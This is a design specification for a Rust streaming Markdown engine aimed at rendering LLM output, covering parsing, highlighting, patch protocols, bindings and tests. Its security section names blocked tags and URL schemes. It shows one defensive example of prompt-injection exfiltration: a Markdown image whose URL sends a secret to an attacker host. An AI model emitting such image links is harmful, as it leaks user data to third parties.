# `fastmd` — Architecture & Design Specification

> **Status:** Draft for Review  
> **License:** MIT (`ZaguanAI`)  
> **Mission:** Build the fastest, most feature-rich, streaming-first Markdown engine for the AI era—written from scratch in Rust and delivered natively across Rust, TypeScript/JS (WASM + NAPI), Python, C, PHP, and Go.

---

## 1. Problem Statement & Core Thesis

Existing Markdown parsers (`pulldown-cmark`, `comrak`, `marked`, `markdown-it`, `goldmark`, `cmark-gfm`) were designed for **static, complete documents**. When applied to streaming LLM output (50–200 chunks/sec across TUIs, CLIs, web apps, and desktop clients), host applications fall into two performance traps:

1. **$O(N^2)$ Full-Document Re-Parsing & Re-Rendering:** Concatenating each token and re-parsing, re-highlighting, re-wrapping, and re-diffing the entire document on every chunk or animation frame.
2. **FFI / GC Boundary Amplification:** In polyglot stacks (JS/WASM, Python, PHP, Go), marshaling thousands of AST objects across language boundaries on every token destroys any native parsing speedup.

**`fastmd`'s thesis:**

- Treat **incremental streaming** as the fundamental primitive, not a regex wrapper around a static parser.
- Keep **parsing, syntax highlighting, sanitization, patching, and terminal layout** inside native Rust memory.
- Cross FFI/WASM **once per chunk** in each direction: _push raw delta bytes in → read a single flat binary patch buffer out_.

---

## 2. Non-Negotiable Invariants & Performance Targets

### 2.1 Hard Engineering Invariants (CI-Gated)

| Invariant                    | Specification                                                                                                                                                                                                                   | Enforcement                                                                                         |
| :--------------------------- | :------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | :-------------------------------------------------------------------------------------------------- |
| **Spec Conformance**         | 100% pass rate on **CommonMark 0.31.2** (~652 tests) + **GFM 0.29** (tables, strikethrough, task lists, autolinks, disallowed raw HTML).                                                                                        | Hard CI gate on every PR.                                                                           |
| **Streaming Equivalence**    | For every valid UTF-8 doc $D$ and arbitrary byte split $D = c_1 \| \dots \| c_k$ (including mid-UTF-8 codepoints and `\r\n` splits): `apply_patches(StreamSession(StrictEventual).push(c_1..c_k).finish()) == parse_static(D)`. | Every spec test run at 1-byte, 3-byte, 7-byte, line, and random splits + `proptest` / `cargo-fuzz`. |
| **Linear Time $O(N)$**       | Zero catastrophic backtracking on adversarial CommonMark (`[[[[...`, `*a *a...`, `> > >...`) or LLM repetition loops.                                                                                                           | Scaling benchmark gate ($t(100\text{KB})/t(10\text{KB}) < 15\times$) + configurable `Limits`.       |
| **Bounded Streaming Memory** | Frontier scratch buffers reset on each update; `AppendOnly` mode trims sealed prefixes for unbounded CLI pipes.                                                                                                                 | Allocation-count regression tests.                                                                  |
| **Encapsulated Safety**      | Safe Rust throughout, except tightly audited, fuzz-tested SIMD byte scanners with scalar fallback.                                                                                                                              | `#![deny(unsafe_code)]` at crate level; narrow `#![allow(unsafe_code)]` only in `simd::*`.          |

### 2.2 Performance & Footprint Targets

| Metric                                                               | Target                                           |
| :------------------------------------------------------------------- | :----------------------------------------------- |
| Static batch parse + HTML (real-world corpus, 1 core)                | **≥ 300–500 MB/s**                               |
| Streaming 100 KB LLM response (10–30 B chunks, HTML + highlight)     | **< 5 ms cumulative**; **p99 < 25 µs / chunk**   |
| Streaming 500-line code block (line-stateful highlight + tail patch) | **< 2 µs / chunk**, **$O(\text{line length})$**  |
| Terminal TUI incremental repaint (only dirty frontier block)         | **< 30 µs / chunk** (0 CPU on sealed scrollback) |
| `fastmd-wasm-slim` (core + HTML/patch + wire, no built-in grammars)  | **≤ 100–120 KB gzipped**                         |
| `fastmd-wasm-full` (+ ~28 built-in language highlighters)            | **≤ 200–250 KB gzipped**                         |

---

## 3. Monorepo Layout & Crate Architecture

### 3.1 Repository Structure

```text
fastmd/
├── Cargo.toml                  # Rust workspace root (edition 2024 / MSRV pinned)
├── docs/
│   └── ARCHITECTURE.md         # Canonical architecture spec
├── spec/
│   ├── commonmark-0.31.2.json  # Official CommonMark 0.31.2 conformance suite
│   ├── gfm-0.29.json           # Official GFM 0.29 extension conformance suite
│   ├── ai-extensions/          # Math, Alerts, Footnotes, XML blocks, Citations, Fence meta
│   ├── streaming/              # Provisional SmartHeal, StrictEventual, AppendOnly golden tests
│   └── security/               # XSS, URL smuggling, prompt-injection image exfiltration tests
├── crates/
│   ├── fastmd-core/            # no_std+alloc: SIMD scanners, incremental engine, Arena IR, Sanitizer
│   ├── fastmd-highlight/       # no_std+alloc: Zero-alloc line-stateful lexer (~28 langs + generic + trait)
│   ├── fastmd-html/            # no_std+alloc: SIMD-escaped HTML + fine-grained Streaming Patch protocol
│   ├── fastmd-term/            # Dual-mode incremental TUI styled-line buffer + streaming ANSI emitter
│   ├── fastmd-math/            # no_std+alloc (optional): Lightweight TeX->MathML & TeX->Unicode
│   ├── fastmd-wire/            # no_std+alloc: Zero-copy flat binary patch & IR wire format
│   ├── fastmd-ffi/             # C ABI (cdylib/staticlib) + cbindgen -> fastmd.h
│   ├── fastmd-cli/             # Reference CLI (streaming ANSI stdout, TUI viewer, inspect)
│   └── fastmd-bench/           # Static + AI streaming latency benchmarks vs existing parsers
└── bindings/
    ├── ts/                     # Phase 2: @fastmd/wasm (slim+full), @fastmd/native (NAPI-RS), @fastmd/dom, @fastmd/react
    ├── python/                 # Phase 2: PyO3 + maturin (ABI3 wheels, GIL-free, buffer protocol)
    ├── c/                      # Phase 3: generated fastmd.h, pkg-config, CMake examples
    ├── php/                    # Phase 3: ext-php-rs native extension + PHP FFI wrapper
    └── go/                     # Phase 3: CGO native package + wazero pure-Go fallback (CGO_ENABLED=0)
```

### 3.2 Crate Dependency Graph

```mermaid
flowchart TD
    core["fastmd-core (no_std + alloc)"]
    hl["fastmd-highlight (no_std + alloc)"]
    math["fastmd-math (optional, no_std + alloc)"]
    html["fastmd-html (no_std + alloc)"]
    term["fastmd-term"]
    wire["fastmd-wire (no_std + alloc)"]
    ffi["fastmd-ffi (C ABI)"]
    cli["fastmd-cli"]
    ts["bindings/ts (WASM + NAPI + DOM/React)"]
    py["bindings/python (PyO3)"]
    php["bindings/php (ext-php-rs + FFI)"]
    go["bindings/go (CGO + wazero)"]

    html --> core
    html -.-> hl
    html -.-> math
    term --> core
    term -.-> hl
    term -.-> math
    wire --> core
    wire --> html
    wire --> term
    ffi --> wire
    cli --> term
    cli --> html
    cli --> hl
    ts --> wire
    py --> wire
    php --> ffi
    go --> ffi
    go -.-> ts
```

> [!NOTE]
> `fastmd-core`, `fastmd-highlight`, `fastmd-html`, `fastmd-math`, and `fastmd-wire` are all `no_std + alloc` compatible by default (with `std` enabled as a default feature for convenience I/O traits and CPU runtime SIMD detection).

---

## 4. `fastmd-core` — Incremental Engine & Hybrid Arena IR

### 4.1 Streaming Input Buffer & Byte Boundary Safety

`StreamSession` accepts arbitrary `&[u8]` chunks (not just `&str`) so network frames, SSE chunks, and pipe reads can be pushed without host-side UTF-8 reassembly:

- **UTF-8 split guard:** `utf8_tail: [u8; 4]` + `utf8_tail_len: u8` buffers up to 3 trailing incomplete UTF-8 bytes across `push()` calls; invalid byte sequences follow UTF-8 replacement (`U+FFFD`) per CommonMark §2.3 (null byte `U+0000` is also replaced with `U+FFFD`).
- **CRLF split guard:** `pending_cr: bool` normalizes `\r` at chunk boundary $i$ followed by `\n` at chunk $i+1$ identically to contiguous `\r\n`.
- **Buffer retention policy:**
  - `StreamingPolicy::StrictEventual`: Retains a single contiguous UTF-8 `String` (`u32` byte offsets up to 4 GiB, capped by `Limits::max_input_bytes`) so rare retroactive re-inlining slices source text with zero copies.
  - `StreamingPolicy::AppendOnly`: Periodically compacts/drains finalized prefix bytes once flushed, maintaining a `base_offset: u64` so unbounded CLI streams run in $O(\text{active block})$ constant memory.

### 4.2 Hybrid Block Arena + Dual Inline Storage

To prevent the classic streaming memory leak (accumulating dead copies of the active tail block's AST on every token), `fastmd-core` separates **sealed storage** from **frontier scratch storage**:

```text
DocumentState
├── source: SourceBuffer                // Contiguous UTF-8 (or compacted window in AppendOnly)
├── blocks: Vec<BlockRecord>            // Top-level blocks in order, each with stable BlockId(u32)
├── open_stack: Vec<OpenBlock>          // Active right-edge container spine (Doc -> Quote -> List -> Para)
├── sealed_nodes: Vec<Node>             // Tight, append-only flat inline/child nodes for sealed blocks
├── frontier_nodes: Vec<Node>           // Reusable scratch Vec<Node> cleared on every frontier update
├── aux: AuxTables                      // Side tables: LinkMeta, FenceMeta, TableMeta, SemanticMeta, CodeLines
└── refs: RefIndex                      // Link ref-defs & footnote defs + reverse block dependency index
```

#### Compact 16-Byte Flat `Node` Layout (`#[repr(C)]`)

```rust
#[repr(C)]
#[derive(Copy, Clone, Debug)]
pub struct Span {
    pub start: u32,
    pub end: u32,
}

#[repr(C)]
#[derive(Copy, Clone, Debug)]
pub struct Node {
    pub kind: NodeKind,     // u8: Text, SoftBreak, HardBreak, Emph, Strong, Strikethrough,
                            //     CodeSpan, Link, Image, InlineMath, HtmlInline, Citation,
                            //     FootnoteRef, TaskMarker, RawText, ...
    pub flags: NodeFlags,   // u8: PROVISIONAL | ESCAPED | AUTOLINK | CHECKED | SAFE_URL | ...
    pub aux: u16,           // Small inline payload (heading level, alert kind, table align) or side-table index
    pub span: Span,         // 8 bytes: slice into source buffer
    pub next_sibling: u32,  // Index of next sibling / end of container -> O(1) subtree skip
}
```

- **Zero pointers, zero `Box`/`Rc`:** Cache-line dense (4 nodes per 64-byte cache line), trivial to serialize into `fastmd-wire`, and traversable iteratively without recursion (eliminating stack-overflow DoS).
- **Revision tracking:** Every `BlockRecord` holds `(id: BlockId, revision: u32, state: BlockState)` so HTML and Terminal renderers detect changes in $O(1)$.

### 4.3 Two-Stage Incremental Algorithm

```mermaid
flowchart LR
    chunk["push(&[u8])"] --> norm["UTF-8 / CRLF / NUL Normalizer"]
    norm --> lines["SIMD Line Scanner (memchr '\\n')"]
    lines --> blk["Stage 1: Stateful CommonMark Block Stack"]
    blk --> seal["Sealed Blocks -> sealed_nodes"]
    blk --> app["Open Multi-Line Blocks (Code/Table) -> Append Line/Row"]
    blk --> front["Active Frontier -> frontier_nodes + SmartHeal"]
    blk --> backref["Late RefDef / Loose List -> RefIndex Invalidation"]
    seal --> delta["Delta / Patch Emitter"]
    app --> delta
    front --> delta
    backref --> delta
```

#### Stage 1: Stateful Line-Driven Block Parser (CommonMark Appendix A)

- Incoming complete lines advance `open_stack` identically to CommonMark's Phase 1 block structure rules (matched container continuations, lazy paragraph continuations, ATX/Setext headings, thematic breaks, fenced/indented code, HTML block types 1–7, GFM table header+delimiter promotion, math `$$`/`\[`, GitHub Alerts `> [!NOTE]`, footnote definitions `[^id]:`, and configured semantic XML blocks).
- The trailing incomplete line (`partial_line`) is evaluated speculatively against the current open block without mutating committed history.
- **Sub-block append fast path:**
  - Inside an open **Fenced Code Block**, each completed line appends a `CodeLineRecord { span, end_highlight_state }` to `aux.code_lines` without re-scanning previous lines. Only `partial_line` is live.
  - Inside an open **GFM Table** (once the delimiter row confirms the table), each completed row appends directly to `aux.table_rows`.

#### Stage 2: Linear-Time Inline Parser (CommonMark §6 + Extensions)

- **SIMD Trigger Scanner (`simd` module):**
  - Uses SSE2 / AVX2 (`x86_64`), NEON (`aarch64`), WASM `simd128`, or SWAR/scalar fallback to skip plain-text spans at GB/s speed until hitting a trigger byte (`\`, `` ` ``, `*`, `_`, `[`, `]`, `!`, `<`, `&`, `~`, `$`, `\n`, and `:`/`@`/`w` when extended autolinks are enabled).
  - Plain text runs become a single `NodeKind::Text(span)` without per-byte branching.
- **Guaranteed $O(N)$ Delimiter & Bracket Resolution:**
  - Implements CommonMark's `openers_bottom[delim_type][len % 3][can_open_and_close]` optimization (eliminates $O(N^2)$ emphasis matching).
  - Tracks `backtick_closer_not_found_mask` so unmatched code-span backtick runs never scan the same suffix twice ($O(N)$ worst-case).
  - Tracks bracket opener stack with active-link pruning to prevent $O(N^2)$ on `[[[[[[...`.

### 4.4 `StreamingPolicy`: Handling Retroactive CommonMark Constructs

CommonMark contains five inherently non-local constructs. `fastmd` handles all five cleanly via `StreamingPolicy`:

| Retroactive Construct                                              | `StrictEventual` (Default — UIs, DOM, TUIs)                                                                                                                   | `AppendOnly` (Linear CLI stdout pipes)                                                     |
| :----------------------------------------------------------------- | :------------------------------------------------------------------------------------------------------------------------------------------------------------ | :----------------------------------------------------------------------------------------- |
| **Setext heading (`foo\n---`)**                                    | Line 1 emits provisional Paragraph; line 2 emits `ReplaceBlock` → `Heading(2)`.                                                                               | Optional 1-line lookahead (default 1) before flushing paragraph line 1.                    |
| **GFM Table (`\| a \| b \|\n\|---\|---\|`)**                       | Line 1 emits provisional Paragraph; line 2 upgrades via `ReplaceBlock` → `Table` (rows 3+ use `AppendBlockContent`).                                          | Buffers line 1 if it contains `\|` until line 2 disambiguates table vs paragraph.          |
| **Late Link Ref-Def (`[foo]: /url`) & Footnote Def (`[^1]: ...`)** | `RefIndex` records `unresolved_blocks[norm_label]`. When the definition arrives, **only those block IDs** re-inline and emit surgical `ReplaceBlock` patches. | Resolves only references defined earlier in the stream; never back-patches flushed output. |
| **List Tight → Loose transition**                                  | Open `List` flips `tight = false` on inter-item blank line and emits targeted `ReplaceBlock` for the open list.                                               | Streams closed items immediately; blank lines affect subsequent items only.                |
| **Blockquote / List lazy continuation**                            | Tracked natively by `open_stack` on the live frontier.                                                                                                        | Same (`open_stack` stays live until blank line or structural terminator).                  |

### 4.5 `ProvisionalMode::SmartHeal` (Zero-Flicker Streaming)

Enabled by default in streaming sessions (opt-out via `ProvisionalMode::StrictRaw`). Runs **only** on the unsealed tail block; disabled automatically on block seal and `finish()` so final output is 100% spec-exact:

| Unfinished Tail Pattern                | `SmartHeal` Behavior                                                                                                                          | Resolution on Close / `finish()`                                                                                               |
| :------------------------------------- | :-------------------------------------------------------------------------------------------------------------------------------------------- | :----------------------------------------------------------------------------------------------------------------------------- |
| `**bold text` / `*em` / `~~del`        | Speculatively closes active openers in LIFO order (`flags                                                                                     | = PROVISIONAL`). Suppresses bare dangling trailing `*`/`**`/`~` with no following content to prevent 1-frame asterisk flicker. | Locks in cleanly when closing delimiter arrives, or reverts to literal text per CommonMark on `finish()`. |
| `` `inline code ``                     | Auto-closes at end of active block (`PROVISIONAL`).                                                                                           | Locks on matching backtick run or reverts on `finish()`.                                                                       |
| `[label` / `[label](https://part`      | Renders styled provisional link text (`PROVISIONAL`, no `href` navigation) and **hides raw incomplete URL text** so URLs never flash visibly. | Upgrades to live `<a href="...">` on closing `)`.                                                                              |
| `![alt](https://part`                  | Emits provisional image placeholder (**never requests a truncated partial URL**).                                                             | Upgrades to `<img>` on closing `)` (subject to `ImagePolicy`).                                                                 |
| `$x^2 + y` / `\(x + y`                 | Auto-closes provisional `InlineMath` once non-empty math content follows (currency-safe: `$50` is never healed as math).                      | Locks on closing `$` / `\)` or reverts on `finish()`.                                                                          |
| ` ```lang\n... ` / `$$` / `<thinking>` | Renders open block container cleanly with `provisional = true`, streaming inner lines incrementally.                                          | Seals on matching closer or `finish()`.                                                                                        |

---

## 5. AI-Era Syntax Extensions & Security Model

### 5.1 Granular Extension Bitflags & Presets

Every extension is controlled via a `Extensions` bitflag struct, with three ergonomic presets:

- **`Preset::CommonMark`:** Zero extensions (strict CommonMark 0.31.2).
- **`Preset::Gfm`:** `TABLES | STRIKETHROUGH | TASK_LISTS | AUTOLINKS | DISALLOWED_RAW_HTML`.
- **`Preset::Ai`:** All GFM flags + `MATH_DOLLAR | MATH_LATEX_DELIMS | GITHUB_ALERTS | FOOTNOTES | SEMANTIC_BLOCKS | FENCE_METADATA | CITATIONS` (each individually toggleable).

#### AI Extension Specifications

1. **Math (`MATH_DOLLAR`, `MATH_LATEX_DELIMS`):**
   - Inline: `$...$` (Pandoc/KaTeX currency-safe rules: no whitespace immediately after opening `$`, no whitespace immediately before closing `$`, closing `$` not immediately followed by an ASCII digit) and `\(...\)`.
   - Display: `$$...$$` and `\[...\]`.
   - Markdown inline rules (`_`, `*`, `\`) are suspended inside math nodes so `x_i + y_j` is preserved verbatim.
2. **GitHub Alerts (`GITHUB_ALERTS`):**
   - Blockquotes beginning with `[!NOTE]`, `[!TIP]`, `[!IMPORTANT]`, `[!WARNING]`, or `[!CAUTION]` parse into `BlockKind::Alert(AlertKind)`.
3. **Footnotes (`FOOTNOTES`):**
   - `[^label]` inline references and `[^label]: ...` multi-paragraph definitions resolved via `RefIndex` (including `StrictEventual` back-patching).
4. **Semantic / Reasoning XML Blocks (`SEMANTIC_BLOCKS`):**
   - Configurable tag registry (default AI set: `thinking`, `thought`, `reasoning`, `artifact`, `tool_call`, `tool_result`; extensible by host callers with per-tag parsing mode: `NestedMarkdown` vs `RawBody`).
   - Parses tag attributes (`<artifact id="1" type="code" title="App.tsx">`) into `SemanticMeta`.
   - **Critical separation:** Parsed as first-class `BlockKind::SemanticBlock`, independent of raw HTML—so `SecurityProfile::StrictAi` blocks dangerous HTML injection (`<script>`, `<iframe>`) while cleanly preserving AI reasoning and artifact containers.
5. **Code Fence Metadata (`FENCE_METADATA`):**
   - Parses rich info strings: ` ```rust title="src/lib.rs" {1,3-5} showLineNumbers ` → `FenceMeta { lang, title, highlight_lines, attrs }`.
   - Recognizes diagram languages (`mermaid`, `graphviz`, `plantuml`, `d2`, configurable) as `FenceKind::Diagram` so renderers emit dedicated diagram hooks instead of running code syntax highlighting.
6. **Inline Citations (`CITATIONS`):**
   - Recognizes unmatched numeric/structured citations (`[1]`, `[1, 2]`, configurable bracket syntax) as `NodeKind::Citation` **only** when not bound to a Markdown link or reference definition—never breaking valid CommonMark links.

### 5.2 Zero-Allocation Security Profiles

| Profile                                     | Raw HTML Handling                                                                                                                                                                                  | URL Scheme Policy                                                                                                                                              | Image Exfiltration Guard (`ImagePolicy`)                                                                                                                                 |
| :------------------------------------------ | :------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | :------------------------------------------------------------------------------------------------------------------------------------------------------------- | :----------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **`StrictAi`** _(default for `Preset::Ai`)_ | Escapes/strips raw HTML by default (optional narrow safe-tag subset; unconditionally blocks `script`, `style`, `iframe`, `object`, `embed`, `form`, `svg`, `math`, and all `on*` / `style` attrs). | Strict allowlist: `http:`, `https:`, `mailto:`, relative paths, `#fragment`. Blocks `javascript:`, `vbscript:`, `data:` (optional safe `data:image/*` opt-in). | Configurable: `BlockExternal`, `Allowlist(domains)`, `Proxy(template)`, or `AllowAll` — defeats prompt-injection exfiltration via `![](https://attacker.com/?q=secret)`. |
| **`StandardSafe`**                          | GitHub-like safe HTML tag/attribute allowlist.                                                                                                                                                     | Safe URL scheme allowlist.                                                                                                                                     | `AllowAll` by default (overridable).                                                                                                                                     |
| **`UnsafeRaw`**                             | Full CommonMark raw HTML passthrough.                                                                                                                                                              | Unfiltered passthrough (used for CommonMark 0.31.2 spec tests).                                                                                                | `AllowAll`.                                                                                                                                                              |

---

## 6. `fastmd-highlight` — Zero-Alloc Line-Stateful Syntax Highlighter

Traditional highlighters (TextMate/Syntect regexes, Shiki JS bundles) are either too slow for per-token streaming or too heavy for lean WASM/native binaries. `fastmd-highlight` uses a **custom zero-allocation, line-stateful lexer architecture**:

```rust
/// Bit-packed end-of-line lexer state (zero heap allocation):
/// encodes active mode (normal, block comment, string, raw string, template expr,
/// embedded HTML script/style), comment nesting depth, and delimiter hash/quote count.
#[derive(Copy, Clone, Eq, PartialEq, Default, Debug)]
pub struct HighlightState(pub u64);

#[repr(u8)]
#[derive(Copy, Clone, Eq, PartialEq, Debug)]
pub enum TokenKind {
    Plain, Keyword, ControlFlow, Type, Function, Macro,
    String, Escape, Number, Constant, Comment, DocComment,
    Operator, Punctuation, Attribute, Tag, Property,
    DiffAdd, DiffDel, DiffHeader,
}

#[repr(C)]
#[derive(Copy, Clone, Debug)]
pub struct Token {
    pub kind: TokenKind,
    pub start: u32,
    pub end: u32,
}

pub trait Highlighter: Send + Sync {
    fn resolve_lang(&self, info: &str) -> LangId;
    fn tokenize_line(
        &self,
        lang: LangId,
        state: HighlightState,
        line: &str,
        out: &mut Vec<Token>,
    ) -> HighlightState;
}
```

### Key Design Properties

- **$O(\text{line})$ streaming:** Each completed line inside a fenced code block saves only its 8-byte `HighlightState`. Line $k+1$ resumes in nanoseconds with zero lookback.
- **No regex engine, no `HashMap`:** Shared SIMD/byte scanning primitives + compile-time length-bucketed sorted slice keyword matching (tiny binary footprint, cache-resident).
- **Built-in Language Coverage (~28 Tier-1 languages + Generic Fallback):**
  - _Systems:_ Rust (including nested `/* */` and `r###"..."###`), C, C++, Go, Zig
  - _Web:_ TypeScript, JavaScript, JSX/TSX, HTML (with embedded CSS/JS state transitions), CSS, JSON/JSONC
  - _Backend/Data:_ Python (triple-quoted + f-strings), PHP, Ruby, Bash/Shell, PowerShell, SQL, GraphQL
  - _JVM/.NET/Mobile:_ Java, Kotlin, C#, Swift
  - _Config/Ops:_ YAML, TOML, Dockerfile, Diff/Patch, Markdown, Protobuf
  - _Tier-2 Fallback:_ Universal generic code tokenizer (strings, `//`/`#`/`/* */` comments, numbers, operators, identifiers) for any unrecognized language.
- **Cargo feature granularity:** `langs-all` (default native), `langs-minimal` (top 8), `no-builtins` (generic + external `Highlighter` trait hook for ultra-slim WASM).

---

## 7. Renderers & Zero-Copy Wire Protocol

### 7.1 `fastmd-html` — Fine-Grained Streaming Patch Protocol

HTML escaping uses SIMD scanning for `& < > " '` (bulk `memcpy` for clean runs). In streaming mode, `HtmlSession::push(&[u8])` returns a single `PatchBatch` containing a flat `Vec<HtmlPatchOp>` referencing byte ranges inside **one contiguous `payload: String`**:

| Patch Op                                       | Semantics                                                                                                                  | Why It Matters                                                           |
| :--------------------------------------------- | :------------------------------------------------------------------------------------------------------------------------- | :----------------------------------------------------------------------- |
| `AppendBlock { id, kind, provisional, html }`  | Insert a new top-level block element (`data-fmd-id="{id}"`).                                                               | $O(1)$ DOM append.                                                       |
| `ReplaceBlock { id, kind, provisional, html }` | Replace an existing block (active frontier paragraph/heading, or rare `StrictEventual` back-patch).                        | Surgical update without touching siblings.                               |
| `AppendBlockContent { id, slot, html }`        | Append a finalized inner unit into an open container slot (`CodeBody` line, `TableBody` row, `ListItems`, `SemanticBody`). | **Eliminates re-serializing 400-line code blocks on every newline.**     |
| `ReplaceBlockTail { id, slot, html }`          | Update only the live incomplete trailing line inside an open code block (`<span data-fmd-tail>`) or partial table row.     | **Only ~60 bytes patched per token inside giant streaming code blocks.** |
| `RemoveBlock { id }`                           | Remove a block (e.g., absorbed during structural merge).                                                                   | Exact DOM cleanup.                                                       |
| `SealBlock { id }`                             | Mark block final (removes `data-fmd-provisional` attribute/class without re-sending HTML).                                 | Zero-cost finalization.                                                  |

### 7.2 `fastmd-term` — Dual-Mode Incremental Terminal & TUI Engine

Built specifically to eliminate high CPU usage in AI CLI/TUI tools:

1. **Internal Representation (`StyledLine` / `StyledSpan`):**
   - `TermStyle` packed into a compact `u64` (fg RGB/indexed, bg RGB/indexed, bold/italic/dim/underline/strikethrough/reverse bits, OSC-8 hyperlink table index).
   - Unicode-accurate wrapping via East Asian width & grapheme cluster boundaries (`unicode-width` + `unicode-segmentation`).
2. **Mode A — Full-Screen TUI Buffer (`TermDocument`):**
   - Caches rendered `Vec<StyledLine>` **per `BlockId`** keyed by `(block.revision, viewport_width)`.
   - On `push(chunk)`: **0 CPU cycles on sealed blocks**; only dirty blocks re-wrap and emit `TermLinePatch` (`InsertLines`, `ReplaceLines`, `RemoveLines`) for direct consumption by Ratatui, Crossterm, or custom TUIs.
   - On terminal resize (`set_width(cols)`): reflows cached IR blocks without re-parsing Markdown or re-running syntax highlighting.
3. **Mode B — Linear Streaming ANSI (`AnsiStream`):**
   - Pairs with `StreamingPolicy::AppendOnly` (or optional ANSI cursor-rewind for active tail lines on interactive TTYs).
   - **Delta-encoded SGR emitter:** Tracks previous active `TermStyle` and emits only changed ANSI parameters, shrinking escape byte volume by ~40–60%.
4. **Rich Terminal Features:**
   - Syntax-highlighted fenced code blocks with rounded/box borders and language/filename header.
   - Box-drawing GFM tables (`┌─┬─┐` / `├─┼─┤` / `└─┴─┘`) with smart column-width allocation and cell wrapping.
   - Colored left-bar GitHub Alerts and dimmed/bordered `<thinking>` semantic blocks.
   - OSC-8 clickable hyperlinks, optional `fastmd-math` Unicode rendering, and automatic `ColorDepth` degradation (`TrueColor` → `Ansi256` → `Ansi16` → `Mono` / `NO_COLOR`).

### 7.3 `fastmd-math` (Optional Crate)

- **Default (`fastmd-html` without `fastmd-math`):** Emits clean semantic passthrough (`<span class="fastmd-math" data-math-style="inline">...</span>` / `<div class="fastmd-math" data-math-style="display">...</div>`) plus a Rust `MathRenderer` callback hook for KaTeX/MathJax/custom renderers.
- **With `fastmd-math` enabled:**
  - **HTML (`TeX → MathML Core`):** Zero-JS lightweight compiler covering standard AI/STEM LaTeX (`\frac`, `\sqrt`, `^`/`_`, Greek letters, operators, `\sum`/`\int`/`\lim`, matrices, delimiters, accents) with graceful fallback to raw TeX span on unknown macros.
  - **Terminal (`TeX → Unicode`):** Converts `\alpha → α`, `x^2 → x²`, `H_2O → H₂O`, `\le → ≤`, `\to → →`, `\sum → ∑`, `\frac{a}{b} → (a)/(b)` for crisp CLI readability.

### 7.4 `fastmd-wire` — Zero-Copy Flat Binary Protocol

All FFI and WASM bindings share one canonical little-endian, 4-byte-aligned binary format so a `push()` call produces **a single flat byte buffer**:

```text
+-------------------------------------------------------------------+
| WireHeader (16 bytes)                                             |
|   magic: [u8; 4] ("FMD1") | version: u16 | flags: u16             |
|   op_count: u32           | payload_offset: u32                   |
+-------------------------------------------------------------------+
| WirePatchOp[0 .. op_count]  (24 bytes each, fixed stride)         |
|   op_kind: u8 | slot: u8 | block_kind: u8 | op_flags: u8          |
|   block_id: u32                                                   |
|   payload_offset: u32 | payload_len: u32                          |
|   meta: u64 (revision / line count / auxiliary flags)             |
+-------------------------------------------------------------------+
| Payload Slab (contiguous UTF-8 HTML / ANSI / raw IR bytes)        |
+-------------------------------------------------------------------+
```

- **WASM:** Rust returns `(ptr, len)` inside WASM linear memory. JS reads ops via a typed `Uint32Array`/`DataView` directly over WASM memory and decodes only dirty string slices via `TextDecoder` — zero JSON, zero intermediate JS AST trees.
- **Native FFI (C / Python / PHP / Go):** Borrows the session's owned scratch buffer directly (valid until next `push()` or `free()`), avoiding copies across the ABI boundary.

---

## 8. Multi-Language Bindings & Packaging Strategy

### Phase 2 — TypeScript/JS & Python (Proving the Polyglot Architecture)

| Target                | Packages                                     | Architecture                                                                                                                                                                                                          |
| :-------------------- | :------------------------------------------- | :-------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **Browser / Edge TS** | `@fastmd/wasm` (`slim` + `full` entrypoints) | Lean `extern "C"` WASM exports + tiny TS wrapper reading `fastmd-wire` directly from linear memory.                                                                                                                   |
| **Node / Bun / Deno** | `@fastmd/native`                             | **NAPI-RS** prebuilt binaries (Linux/macOS/Windows x64 + arm64), zero-copy `Uint8Array` / `Buffer` wire views.                                                                                                        |
| **Web UI Adapters**   | `@fastmd/dom`, `@fastmd/react`               | `<2 KB` zero-dep DOM applier (`insertAdjacentHTML` + `<template>` for all 6 patch ops). `@fastmd/react` mounts a ref container driven directly by `@fastmd/dom`, bypassing React VDOM diffing on every token.         |
| **Python**            | `fastmd` (PyPI)                              | **PyO3 + maturin** (`abi3` wheels for Python 3.9+), releases GIL (`allow_threads`) during batch/push, exposes `memoryview` wire buffer + ergonomic sync/async iterators (`async for patch in session.aiter(chunks)`). |

### Phase 3 — C ABI, PHP & Go

| Target                             | Artifacts                                 | Architecture                                                                                                                                                                                              |
| :--------------------------------- | :---------------------------------------- | :-------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **C / C++ / Zig / Swift / Kotlin** | `libfastmd.{so,dylib,dll,a}` + `fastmd.h` | `fastmd-ffi` opaque-handle C ABI (`fmd_session_new`, `fmd_session_push`, `fmd_session_finish`, `fmd_session_free`), `cbindgen`-generated header, zero-copy borrowed `FmdSlice`.                           |
| **PHP**                            | `ext-fastmd` + `zaguan/fastmd-php`        | Native **`ext-php-rs`** extension for max throughput (Laravel/Symfony/FrankenPHP) + pure-PHP **`FFI`** wrapper over `libfastmd` for frictionless installs.                                                |
| **Go**                             | `github.com/zaguanai/fastmd-go`           | **Dual path via build tags:** CGO native binding (1 batched CGO call per chunk returning flat `fastmd-wire` buffer) **plus** automatic `CGO_ENABLED=0` fallback embedding `fastmd-wasm` via **`wazero`**. |

---

## 9. Verification, Fuzzing & Benchmarking Plan

1. **Official Conformance Gate:**
   - Automated test runner loading `spec/commonmark-0.31.2.json` and `spec/gfm-0.29.json`.
   - Every spec test executes in static mode **and** 5 streaming split modes (`chunk_size = 1, 3, 7, line, random`).
2. **Property Testing & Fuzzing (`proptest` + `cargo-fuzz`):**
   - `fuzz_streaming_equivalence`: arbitrary input + arbitrary chunk boundaries (including mid-UTF-8) asserting `stream(StrictEventual) == static`.
   - `fuzz_simd_parity`: compares AVX2/SSE2/NEON/WASM128 scanners byte-for-byte against scalar reference across all lengths `0..128` and alignments.
   - `fuzz_adversarial_linear`: verifies no panics, no OOM, and strictly linear runtime on pathological bracket/emphasis/table/fence nesting.
3. **Comparative Benchmarks (`fastmd-bench`):**
   - **Static MB/s:** vs `pulldown-cmark`, `comrak`, `markdown-rs`, `cmark-gfm`, `marked`, `markdown-it`, `goldmark`.
   - **AI Streaming Suite (headline benchmark):** Replays realistic LLM streams (short chat, 50 KB coding response with 400-line files, dense GFM tables + LaTeX + `<thinking>`) at 5–25 byte chunks, reporting cumulative CPU ms, p50/p95/p99 µs/chunk, peak RSS, and allocation count across both HTML/Patch and Terminal TUI modes.

---

## 10. Phased Execution Roadmap

| Milestone                                                                         | Scope                                                                                                                                                                             | Exit Gate                                                                                                        |
